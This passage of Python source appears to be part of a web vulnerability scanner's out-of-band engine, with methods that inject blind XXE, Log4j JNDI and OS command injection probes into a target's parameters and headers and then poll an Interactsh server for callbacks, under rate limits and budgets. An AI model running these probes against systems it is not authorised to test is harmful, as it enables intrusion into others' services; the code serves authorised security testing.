        3. Poll for verify callback
        """
        from core.rate_limiter import rate_limiter
        domain = _domain_of(url)
        issued_at = datetime.now(timezone.utc)

        self._ensure_interactsh_session()
        xxe_payload = self.build_xxe_payload()
        cid = xxe_payload["correlation_id"]
        callback_url = f"http://{xxe_payload['subdomain']}"

        if exec_logger:
            exec_logger.add_log("OOB Blind XXE", "START",
                f"Testing blind XXE on {url} | callback: {callback_url}")

        inject_details = []

        budget = self.budget_for("xxe", attack_policy)

        # The SVG upload payload is intentionally not dispatched here: upload
        # is a mutation and 2C does not grant automatic mutation permission.
        payload_items = [
            (name, value)
            for name, value in xxe_payload["payloads"].items()
            if name != "svg_upload"
        ]

        # One shared budget covers all passive/read-only-safe XXE probes.
        for payload_name, payload_xml in payload_items[:budget]:
            try:
                rate_limiter.wait(domain)
                resp = requests.post(
                    url,
                    data=payload_xml,
                    headers={"Content-Type": content_type},
                    timeout=8, verify=False
                )
                inject_details.append({
                    "payload": payload_name,
                    "status": resp.status_code,
                    "content_type": content_type,
                })
            except Exception as e:
                inject_details.append({"payload": payload_name, "error": str(e)})

        # Poll for OOB interaction
        if exec_logger:
            exec_logger.add_log("OOB Blind XXE", "PROCESSING",
                f"Polling OOB server for correlation_id: {cid}")

        poll_result = self.poll_logs(
            cid,
            issued_at=issued_at,
            vuln_type="xxe",
            injection_attempts=len(inject_details),
        )

        result = {
            "status": poll_result["status"],
            "found": poll_result["found"],
            "correlation_id": cid,
            "callback_url": callback_url,
            "dtd_url": xxe_payload["dtd_url"],
            "injection_attempts": len(inject_details),
            "injection_details": inject_details,
            "poll_duration": poll_result["poll_duration"],
            "interactions": poll_result.get("interactions", []),
            "oob_ledger": poll_result.get("oob_ledger", {}),
            "poc_details": poll_result.get("poc_details", {}),
        }

        if exec_logger:
            status_log = "WARNING" if poll_result["found"] else "SUCCESS"
            exec_logger.add_log("OOB Blind XXE", status_log,
                f"Result: {poll_result['status']} | Interactions: {poll_result.get('interaction_count', 0)}")

        return result

    def test_log4j(
        self,
        url: str,
        params: str = "",
        exec_logger=None,
        attack_policy: Any = None,
        insertion_points: Any = None,
    ) -> Dict[str, Any]:
        """
        Full Log4j JNDI injection test:
        1. Generate JNDI payloads
        2. Inject via parameters dan headers
        3. Poll for verify callback
        """
        from core.rate_limiter import rate_limiter
        try:
            from core.oob_policy import resolve_points as _resolve_oob_points
        except Exception:
            _resolve_oob_points = None
        domain = _domain_of(url)
        issued_at = datetime.now(timezone.utc)

        self._ensure_interactsh_session()
        log4j_payload = self.build_log4j_payload()
        cid = log4j_payload["correlation_id"]
        subdomain = log4j_payload["subdomain"]

        if exec_logger:
            exec_logger.add_log("OOB Log4j", "START",
                f"Testing Log4j JNDI on {url} | callback: {subdomain}")

        inject_details = []

        param_list = [p.strip() for p in params.split(",")] if params else [
            "q", "search", "query", "input", "data", "value",
            "name", "username", "email", "message", "text",
        ]

        header_candidates = list(log4j_payload["header_vectors"].items())
        parameter_candidates = [
            (param, payload_name, payload)
            for param in param_list
            for payload_name, payload in log4j_payload["payloads"].items()
        ]
        candidates = []
        for index in range(max(len(header_candidates), len(parameter_candidates))):
            if index < len(header_candidates):
                header_name, payload = header_candidates[index]
                candidates.append(("header", header_name, "", payload))
            if index < len(parameter_candidates):
                param, payload_name, payload = parameter_candidates[index]
                candidates.append(("query", param, payload_name, payload))

        budget = self.budget_for("log4j", attack_policy)
        if insertion_points and _resolve_oob_points is not None:
            resolved_params = [
                str(p.get("name") if isinstance(p, dict) else p)
                for p in _resolve_oob_points(insertion_points, param_list, budget)
            ]
            resolved_params = [p for p in resolved_params if p]
            if resolved_params:
                param_list = resolved_params
                parameter_candidates = [
                    (param, payload_name, payload)
                    for param in param_list
                    for payload_name, payload in log4j_payload["payloads"].items()
                ]
                candidates = []
                for index in range(max(len(header_candidates), len(parameter_candidates))):
                    if index < len(header_candidates):
                        header_name, payload = header_candidates[index]
                        candidates.append(("header", header_name, "", payload))
                    if index < len(parameter_candidates):
                        param, payload_name, payload = parameter_candidates[index]
                        candidates.append(("query", param, payload_name, payload))
        for location, name, payload_name, payload in candidates[:budget]:
            vector = (
                f"Header: {name}"
                if location == "header"
                else f"Param: {name} ({payload_name})"
            )
            try:
                rate_limiter.wait(domain)
                if location == "header":
                    resp = requests.get(
                        url,
                        headers={name: payload},
                        timeout=8,
                        verify=False,
                    )
                else:
                    test_url = f"{url}{'&' if '?' in url else '?'}{name}={quote(payload)}"
                    resp = requests.get(test_url, timeout=8, verify=False)
                inject_details.append({"vector": vector, "status": resp.status_code})
            except Exception as e:
                inject_details.append({"vector": vector, "error": str(e)})

        # Poll for OOB interaction
        if exec_logger:
            exec_logger.add_log("OOB Log4j", "PROCESSING",
                f"Polling OOB server for correlation_id: {cid}")

        poll_result = self.poll_logs(
            cid,
            issued_at=issued_at,
            vuln_type="log4j",
            injection_attempts=len(inject_details),
        )

        result = {
            "status": poll_result["status"],
            "found": poll_result["found"],
            "correlation_id": cid,
            "subdomain": subdomain,
            "injection_attempts": len(inject_details),
            "injection_details": inject_details,
            "poll_duration": poll_result["poll_duration"],
            "interactions": poll_result.get("interactions", []),
            "oob_ledger": poll_result.get("oob_ledger", {}),
            "poc_details": poll_result.get("poc_details", {}),
        }

        if exec_logger:
            status_log = "WARNING" if poll_result["found"] else "SUCCESS"
            exec_logger.add_log("OOB Log4j", status_log,
                f"Result: {poll_result['status']} | Interactions: {poll_result.get('interaction_count', 0)}")

        return result

    def test_oob_rce(
        self,
        url: str,
        params: str = "",
        exec_logger=None,
        attack_policy: Any = None,
        insertion_points: Any = None,
    ) -> Dict[str, Any]:
        """
        Full OOB OS Command Injection test:
        1. Generate RCE OOB payloads
        2. Inject ke parameters
        3. Poll for verify callback
        """
        from core.rate_limiter import rate_limiter
        try:
            from core.oob_policy import resolve_points as _resolve_oob_points
        except Exception:
            _resolve_oob_points = None
        domain = _domain_of(url)
        issued_at = datetime.now(timezone.utc)

        self._ensure_interactsh_session()
        rce_payload = self.build_rce_oob_payload()
        cid = rce_payload["correlation_id"]
        callback_url = rce_payload["callback_url"]

        if exec_logger:
            exec_logger.add_log("OOB RCE", "START",
                f"Testing OOB RCE on {url} | callback: {callback_url}")

        param_list = [p.strip() for p in params.split(",")] if params else [
            "cmd", "exec", "command", "ping", "host", "ip",
            "query", "search", "input", "data", "file", "path",
            "url", "q", "shell", "bash", "sh",
        ]

        inject_details = []

        payload_items = list(rce_payload["payloads"].items())
        candidates = [
            (param, payload_name, payload)
            for index in range(max(len(param_list), len(payload_items)))
            for param, payload_name, payload in [(
                param_list[index % len(param_list)],
                payload_items[index % len(payload_items)][0],
                payload_items[index % len(payload_items)][1],
            )]
            if param_list and payload_items
        ]

        budget = self.budget_for("rce", attack_policy)
        if insertion_points and _resolve_oob_points is not None:
            resolved_params = [
                str(p.get("name") if isinstance(p, dict) else p)
                for p in _resolve_oob_points(insertion_points, param_list, budget)
            ]
            resolved_params = [p for p in resolved_params if p]
            if resolved_params:
                param_list = resolved_params
                candidates = [
                    (param, payload_name, payload)
                    for index in range(max(len(param_list), len(payload_items)))
                    for param, payload_name, payload in [(
                        param_list[index % len(param_list)],
                        payload_items[index % len(payload_items)][0],
                        payload_items[index % len(payload_items)][1],
                    )]
                    if param_list and payload_items
                ]
        for param, payload_name, payload in candidates[:budget]:
            try:
                rate_limiter.wait(domain)
                test_url = f"{url}{'&' if '?' in url else '?'}{param}={quote(payload)}"
                resp = requests.get(test_url, timeout=8, verify=False)
                inject_details.append({
                    "location": "query",
                    "param": param,
                    "payload_type": payload_name,
                    "status": resp.status_code,
                })
            except Exception as e:
                inject_details.append({"location": "query", "param": param, "error": str(e)})

        # Poll for OOB interaction
        if exec_logger:
            exec_logger.add_log("OOB RCE", "PROCESSING",
                f"Polling OOB server for correlation_id: {cid}")

        poll_result = self.poll_logs(
            cid,
            issued_at=issued_at,
            vuln_type="rce",
            injection_attempts=len(inject_details),
        )

        result = {
            "status": poll_result["status"],
            "found": poll_result["found"],
            "correlation_id": cid,
            "callback_url": callback_url,
            "injection_attempts": len(inject_details),
            "injection_details": inject_details,
            "poll_duration": poll_result["poll_duration"],
            "interactions": poll_result.get("interactions", []),
            "oob_ledger": poll_result.get("oob_ledger", {}),
            "poc_details": poll_result.get("poc_details", {}),
        }

        if exec_logger:
            status_log = "WARNING" if poll_result["found"] else "SUCCESS"
            exec_logger.add_log("OOB RCE", status_log,
                f"Result: {poll_result['status']} | Interactions: {poll_result.get('interaction_count', 0)}")

        return result


class _UnavailableOOBEngine:
    """Import-safe placeholder when OOB is not configured.

    OOB is an optional capability.  Importing an unrelated HTTP, browser, or
    recon tool must not crash the whole application merely because the
    operator did not configure an Interactsh domain.  If an OOB-dependent tool
    is actually selected, fail at that tool boundary with a clear diagnostic
    instead of constructing malformed canaries or silently claiming coverage.
    """

    available = False
    # A reserved, non-routable marker is sufficient for browser redirect
    # probes, which only need a unique destination string and intentionally
    # abort before navigating to it.  Network-backed OOB methods below still
    # fail closed through __getattr__.
    domain = "oob.invalid"

    def generate_correlation_id(self, vuln_type: str) -> str:
        return f"{vuln_type}-{_random_id(6)}"

    def __getattr__(self, name: str):
        def unavailable(*_args, **_kwargs):
            raise RuntimeError(
                f"OOB capability '{name}' unavailable: OOB_DOMAIN must be configured"
            )

        return unavailable


# Global instance.  OOB is intentionally lazy/optional: Phase 1 and ordinary
# recon imports remain usable without an OOB server, while OOB tool execution
# still fails closed with an explicit typed boundary error.
oob_engine = OOBEngine() if OOB_DOMAIN else _UnavailableOOBEngine()


__all__ = [
    "OOBEngine",
    "OOB_DEFAULT_BUDGETS",
    "OobLedgerV1",
    "oob_engine",
]
